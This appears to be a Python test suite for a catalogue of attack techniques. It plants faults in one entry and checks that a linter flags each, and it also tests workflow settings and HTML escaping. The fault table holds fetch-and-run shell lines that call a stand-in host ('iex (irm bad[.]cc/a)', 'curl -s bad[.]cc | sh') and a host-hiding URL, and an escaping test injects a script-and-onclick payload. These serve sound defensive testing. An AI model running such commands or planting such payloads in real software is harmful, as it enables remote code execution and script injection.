"""Plant one fault at a time in a copy of the library and see that the check names it."""
import json
import pathlib
import shutil
import subprocess
import sys
import tempfile
import unittest

ROOT = pathlib.Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))
import build  # noqa: E402
import check  # noqa: E402
import library  # noqa: E402

TARGET = "readme-paste-trap.yaml"
LINE = "report_to:\n- "
FAULTS = {
    "live address": ("[live address]", LINE, LINE + "See https://bad.example.com/x now. "),
    "bare host": ("[live address]", LINE, LINE + "See bad-host.cc now. "),
    "link to a host not on the list": ("[live address]", "url: https://www.jamf.com/", "url: https://evil.example/"),
    "link that hides its host": ("[schema]", "url: https://www.jamf.com/", "url: https://evil.example\\@www.jamf.com/"),
    "raw command": ("[command]", LINE, LINE + "Paste iex (irm bad[.]cc/a) here. "),
    "piped command": ("[command]", LINE, LINE + "curl -s bad[.]cc | sh "),
    "install command": ("[command]", LINE, LINE + "pip install something "),
    "unknown related id": ("[related]", "related:\n", "related:\n- no-such-entry\n"),
    "e-mail": ("[e-mail]", LINE, LINE + "Write to someone@users.example.com "),
    "wallet": ("[wallet]", LINE, LINE + "0x52908400098527886E0F7030069857D2E4169EE7 "),
    "account handle": ("[name]", LINE, LINE + "Run by @some-user "),
    "repository name": ("[name]", LINE, LINE + "See some-user/free-tool "),
    "value outside a closed list": ("[schema]", "evidence_level: followed", "evidence_level: certain"),
    "unknown field": ("[schema]", "status: published", "status: published\nextra: x"),
    "key twice": ("[yaml]", "status: published", "status: published\nstatus: published"),
    "id used twice": ("[id]", "id: readme-paste-trap", "id: star-stuffing"),
    "unknown case": ("[case link]", "case: encrypted-powershell-kit", "case: no-such-case"),
    "word not used here": ("[wording]", LINE, LINE + "A novel trick. "),
    "long dash": ("[wording]", LINE, LINE + "One \u2014 two "),
}


class Faults(unittest.TestCase):
    def check(self, root, *more):
        return subprocess.run([sys.executable, str(ROOT / "check.py"), "--root", str(root), *more],
                              capture_output=True, text=True)

    def copy(self, tmp):
        root = pathlib.Path(tmp) / "copy"
        shutil.copytree(ROOT, root, ignore=shutil.ignore_patterns(".git", "internal", "__pycache__"))
        return root

    def test_clean_copy_passes(self):
        with tempfile.TemporaryDirectory() as tmp:
            # A bad rule is left out by the build, so it does not fail here: that would stop the feeds too.
            self.assertEqual(check.examine(self.copy(tmp))[0], [])

    def test_each_fault_is_named(self):
        for label, (tag, old, new) in FAULTS.items():
            with self.subTest(label), tempfile.TemporaryDirectory() as tmp:
                root = self.copy(tmp)
                path = root / "techniques" / TARGET
                text = path.read_text(encoding="utf-8")
                self.assertIn(old, text)
                path.write_text(text.replace(old, new, 1), encoding="utf-8")
                result = self.check(root)
                self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
                self.assertIn(tag, result.stdout)

    def test_missing_case_file_and_listed_account(self):
        with tempfile.TemporaryDirectory() as tmp:
            root, cases = self.copy(tmp), pathlib.Path(tmp) / "cases-repo"
            for case in library.load(root)[0]["cases"]:
                (cases / "cases" / case).mkdir(parents=True)
                (cases / "cases" / case / "index.md").write_text("x")
            (cases / "CHANGELOG.md").write_text("x")
            rows = "type,value\nurl,https://github.com/plainname/thing\n"
            (cases / "cases" / "weex-mcp-unclaimed-name" / "indicators.csv").write_text(rows)
            self.assertEqual(check.examine(root, cases)[0], [])
            path = root / "techniques" / TARGET
            path.write_text(path.read_text(encoding="utf-8").replace(LINE, LINE + "Owned by plainname. ", 1), encoding="utf-8")
            (cases / "cases" / "encrypted-powershell-kit" / "index.md").unlink()
            result = self.check(root, "--cases", str(cases))
            self.assertEqual(result.returncode, 1)
            self.assertIn("[name]", result.stdout)
            self.assertIn("[case link]", result.stdout)

    def test_workflow_file_is_valid(self):
        jobs = library.read_yaml(ROOT / ".github/workflows/website.yml")["jobs"]
        # The test libraries stay out of the workflow that publishes: they cannot hold it back or reach its files.
        self.assertEqual(set(jobs), {"build", "publish", "rules"})
        self.assertEqual(jobs["publish"]["needs"], "build")
        # A rule that was left out fails the run after the site is published, and has no say in the publishing.
        self.assertIn(f'"$code" -eq {build.RULES_LEFT_OUT} ', [s for s in jobs["build"]["steps"] if s.get("id") == "site"][0]["run"])
        self.assertIn(f'"$code" -eq {build.WARNED} ', [s for s in jobs["build"]["steps"] if s.get("id") == "site"][0]["run"])
        self.assertEqual(jobs["build"]["outputs"], {"rules": "${{ steps.site.outputs.rules }}", "tests": "${{ steps.tests.outputs.tests }}"})
        self.assertEqual(jobs["rules"]["needs"], ["build", "publish"])
        self.assertEqual(jobs["rules"]["if"], "${{ !cancelled() && (needs.build.outputs.rules != '' || needs.build.outputs.tests != '') }}")
        self.assertIn("exit 1", jobs["rules"]["steps"][0]["run"])
        self.assertEqual({name for name in jobs if "permissions" in jobs[name]}, {"publish"})
        # The check of names and the times in the feeds need the whole history of both repositories.
        self.assertEqual([s["with"]["fetch-depth"] for s in jobs["build"]["steps"] if s.get("uses", "").startswith("actions/checkout@")], [0, 0])
        self.assertNotIn("requirements-test.txt", (ROOT / ".github/workflows/website.yml").read_text())
        other = library.read_yaml(ROOT / ".github/workflows/libraries.yml")
        self.assertEqual(other["permissions"], {"contents": "read"})
        self.assertTrue(other["concurrency"]["group"].startswith("libraries-"))
        self.assertNotIn("pull_request_target", (ROOT / ".github/workflows/libraries.yml").read_text())
        steps = other["jobs"]["libraries"]["steps"]
        self.assertEqual({s["uses"].split("@")[0] for s in steps if "uses" in s}, {"actions/checkout", "actions/setup-python"})
        self.assertTrue([s for s in steps if "unittest" in s.get("run", "")])
        self.assertTrue([s for s in other["jobs"]["libraries"]["steps"] if "-r requirements-test.txt" in s.get("run", "")])
        self.assertFalse([job for job in other["jobs"].values() if "permissions" in job])
        self.assertTrue(all("run" in s or "uses" in s for job in jobs.values() for s in job["steps"]))

    def test_every_check_is_on_the_page_and_in_the_export(self):
        files = build.render(ROOT, left_out=check.examine(ROOT)[1], detections=True)
        exported = {x["id"]: x for x in json.loads(files["entries.json"])["entries"]}
        for _, entry in library.load(ROOT)[2]:
            with self.subTest(entry["id"]):
                checks = [c["look_for"] for slot in entry["detection"].values() for c in slot]
                self.assertGreaterEqual(len(checks), 2)
                page = files[f'techniques/{entry["id"]}.html'].decode()
                for text in checks:
                    self.assertIn(f"<li>{build.e(text)}", page)
                self.assertEqual(exported[entry["id"]]["detection"], entry["detection"])

    def test_text_from_entries_is_escaped(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = self.copy(tmp)
            path = root / "techniques" / TARGET
            path.write_text(path.read_text(encoding="utf-8").replace(
                LINE, LINE + "'<script>alert(1)</script>\" onclick=\"x'\n- ", 1), encoding="utf-8")
            for name, data in build.render(root, left_out=check.examine(root)[1]).items():
                if name.endswith(".html"):
                    self.assertNotIn("<script>alert", data.decode())
                    self.assertNotIn('" onclick="', data.decode())


if __name__ == "__main__":
    unittest.main()
